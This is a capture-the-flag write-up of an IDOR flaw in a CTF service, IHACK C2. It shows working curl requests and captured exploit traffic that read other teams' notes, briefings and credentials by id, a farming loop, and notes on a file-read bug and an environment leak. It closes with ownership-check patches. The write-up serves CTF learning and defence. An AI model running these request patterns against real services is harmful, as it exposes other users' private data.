# IHACK C2 — Broken Object-Level Authorization (IDOR)

**Event:** i-Hack Attack & Defence CTF 2026
**Service:** IHACK C2 — Java / Javalin, port **8043**, 3 flagstores (`notes`, `briefings`, `credentials`)
**Class:** IDOR / Broken Object-Level Authorization (BOLA)
**Impact:** Any authenticated user can read every other team's flags.
**Status:** Exploited and farmed; confirmed from captured traffic.

---

## 1. Summary

IHACK C2 is a Javalin web app that stores a flag each round inside a user's
**note**, **briefing**, and **credential** records. The read-by-id endpoints
return a record's body given only its id, **without checking that the record
belongs to the requesting user**. Because the gameserver publishes those ids as
public *attack data* every round, any player can register a throwaway account
and read every victim's flag directly.

Three flagstores, one root cause. The fix is a single ownership check per
endpoint.

---

## 2. Recon

The service source lives on the vulnbox at `/services/ihackc2` (Maven project,
routes in `Main.java`, storage model in `Store.java`). In A/D every box is
identical, so reading our own source maps the bug on all 29 opponents.

Grepping the routes:

```
grep -rniE "@?(get|post)\(|path|flag|Store" src --include=*.java
```

surfaced a REST API (Javalin `app.get(...)`, `app.post(...)`). The interesting
handlers:

| Route | Handler behaviour |
|---|---|
| `POST /api/auth/register` | create user → returns a JWT session token |
| `POST /api/auth/login` | returns a JWT session token |
| `GET /api/notes` | `store.notesFor(user.uid())` — **own** notes only |
| `GET /api/notes/{id}` | `ctx.pathParam("id")` → returns `{id,title,body}` |
| `GET /api/briefings` | `store.briefsFor(user.uid())` — **own** briefings only |
| `GET /api/briefings/{id}` | `ctx.pathParam("id")` → returns `{id,title,body}` |
| `GET /api/credentials` | `store.credsByToken(ctx.cookie("c2_token"))` |

The list endpoints are correctly scoped to `user.uid()`. The **read-by-id**
endpoints are not — they fetch by id and return the body with no owner check.
The flag is in the `body` (notes/briefings) or `secret` (credentials) field.

> Decoys in the source worth ignoring under time pressure: a `dbEscape` "dead
> path" comment on `POST /api/credentials` (a SQLi red herring), and a few
> genuinely separate bugs noted in §7.

---

## 3. The vulnerability

`GET /api/notes/{id}` and `GET /api/briefings/{id}` take an id from the path,
look the record up globally, and return its body — there is no
`record.owner == session.uid` check. This is textbook IDOR / BOLA.

It matters here because the gameserver's **attack data** hands every player the
exact ids each round. `ihack attack-info ihackc2 <team>` returns, per user:

```json
{"u":"i6ju6fnj","brief":"042396ba-9c27-48fd-8c2d-f28d48425c99"}
{"u":"8gcr6uf2","note":"21f48212-2ba3-416e-be4b-50d672f0a2ae"}
{"u":"xyekqeon","cred":"f844a1cc-5f6f-4b93-bb1a-6b75214ed8bf"}
```

So the loop is: for each published `brief`/`note`/`cred` id, read it back and
scrape the flag.

### Authentication

The read endpoints require a session, but *any* session works — ownership is
never checked. Register a throwaway account (password must be **8–64 chars**;
a 1-char password silently returns `{"error":"password must be 8-64 characters"}`
and every later call then fails with `{"error":"session required"}`).

`register`/`login` return a **JWT**; the service authenticates via the
`Authorization: Bearer <JWT>` header (the `c2_session` cookie also works).

---

## 4. Proof (stolen from our own traffic)

Running **Tulip** on our vulnbox captured an opponent exploiting *us* — the
single most reliable confirmation of the exact request shape:

```
# Tulip flow — service: ihackc2, tick 211, flag-out
GET /api/notes/2857f8e1-087e-4dc3-8de4-7d4f6864c198 HTTP/1.1
Host: 10.80.3.2:8043
User-Agent: python-requests/2.32.3
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ6YnVuNzli...

HTTP/1.1 200 OK
Content-Type: application/json

{"title":"handoff","id":"2857f8e1-087e-4dc3-8de4-7d4f6864c198",
 "body":"IK4GPE002VDC97TMIH1RAWW3RF5ARK4="}
```

The `body` is the flag. This confirmed both the endpoint and that auth is
`Authorization: Bearer <JWT>` — our first exploit attempt sent the token without
the `Bearer ` prefix and got `session required`; adding the prefix fixed it.

---

## 5. Manual exploitation

```bash
IP=10.80.14.2 ; B=http://$IP:8043
# 1. register (password >= 8 chars!) and keep the JWT
TOKEN=$(curl -s -X POST $B/api/auth/register -H 'Content-Type: application/json' \
  -d '{"username":"zz'$RANDOM'","password":"Passw0rd123","callsign":"zz"}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')

# 2. read a victim briefing / note by id (ids from `ihack attack-info ihackc2 14`)
curl -s -H "Authorization: Bearer $TOKEN" $B/api/briefings/<brief_id>
curl -s -H "Authorization: Bearer $TOKEN" $B/api/notes/<note_id>
# -> {"...":"...","body":"<FLAG>"}
```

For the `credentials` flagstore, the published `cred` id is the victim's desk
token; `GET /api/credentials` returns `credsByToken(c2_token cookie)`:

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H "Cookie: c2_token=<cred_id>" $B/api/credentials
```

---

## 6. Automated farming

The exploit is wired into the repo's farm as `exploits/ihackc2.py`. Per target
it: registers a throwaway account → pulls that round's ids from
`ihack attack-info ihackc2 <team>` → reads each `brief`/`note`/`cred` → scrapes
`[A-Z0-9]{31}=`. The farm runs it against all 29 teams every tick and submits
via `PUT http://flag.i-hack.online/flags` with the `X-Team-Token` header.

```bash
source ~/ihack/.venv/bin/activate   # the exploit shells out to `ihack`
python3 -m farm run                 # attack + submit loop
python3 -m farm stats               # watch ACCEPTED climb
```

### Gotchas hit during the game
- **`password must be 8-64 characters`** — register fails silently with a short
  password; everything downstream then says `session required`.
- **`Authorization: Bearer`**, not a raw token or a cookie — confirmed via Tulip.
- **Service slug is `ihackc2`**, not `c2` (`ihack services` lists the real names).
- **`AsyncLibraryNotFoundError`** from the `ihack` client is a local
  `sniffio`/`aiologic` version mismatch (fix: `pip install -U sniffio aiologic`),
  not an organizer block — the request to `ihack-main` succeeds first.
- **`attempt to write a readonly database`** / client cache errors come from
  running tools as `root` then `player2`; keep one user, and `rm -f farm.db*`.

---

## 7. Other findings in the same service

- `GET /api/loot/download?name=...` → `Files.readString(file)` with no path
  sanitisation — **arbitrary file read (LFI)**. A second, independent flag path
  (e.g. read the sqlite vault directly).
- The 500 error handler returns `System.getenv()` in the response — **env/secret
  leak** on any triggered exception.
- `POST /api/credentials` routes `name` through `dbEscape` on a "dead path" — a
  deliberate SQLi decoy; don't waste time on it.

---

## 8. Remediation (defence)

One ownership check per read-by-id endpoint. In `Main.java`:

```java
// GET /api/notes/{id}
var note = store.note(ctx.pathParam("id"));
if (note == null || !note.owner().equals(user.uid())) { ctx.status(404); return; }
ctx.json(Map.of("id", note.id(), "title", note.title(), "body", note.body()));
```

Apply the same `owner().equals(user.uid())` guard to `GET /api/briefings/{id}`.
For `GET /api/credentials`, derive the token from the **session**, never from a
client-supplied `c2_token` cookie that can name another user.

**Do not break the checker:** it registers its own account and reads back its
*own* notes/briefings, so an ownership check is safe — it never needs to read
another user's record. Patch the hole, keep the feature, `rebuild`, then verify
a normal create→read still returns 200.

Also worth patching the same hour: the `/api/loot/download` LFI and the
`System.getenv()` leak in the error handler.

---

## 9. Timeline

1. Read `Main.java` / `Store.java` on our own vulnbox → spotted the unchecked
   read-by-id endpoints.
2. Confirmed the request/response and auth format from a **Tulip** capture of an
   opponent stealing our flag (`IK4GPE002VDC97TMIH1RAWW3RF5ARK4=`, tick 211).
3. Built `exploits/ihackc2.py`, fixed the password + `Bearer` + slug issues.
4. Farmed all 29 teams; patched our own box with the ownership check.
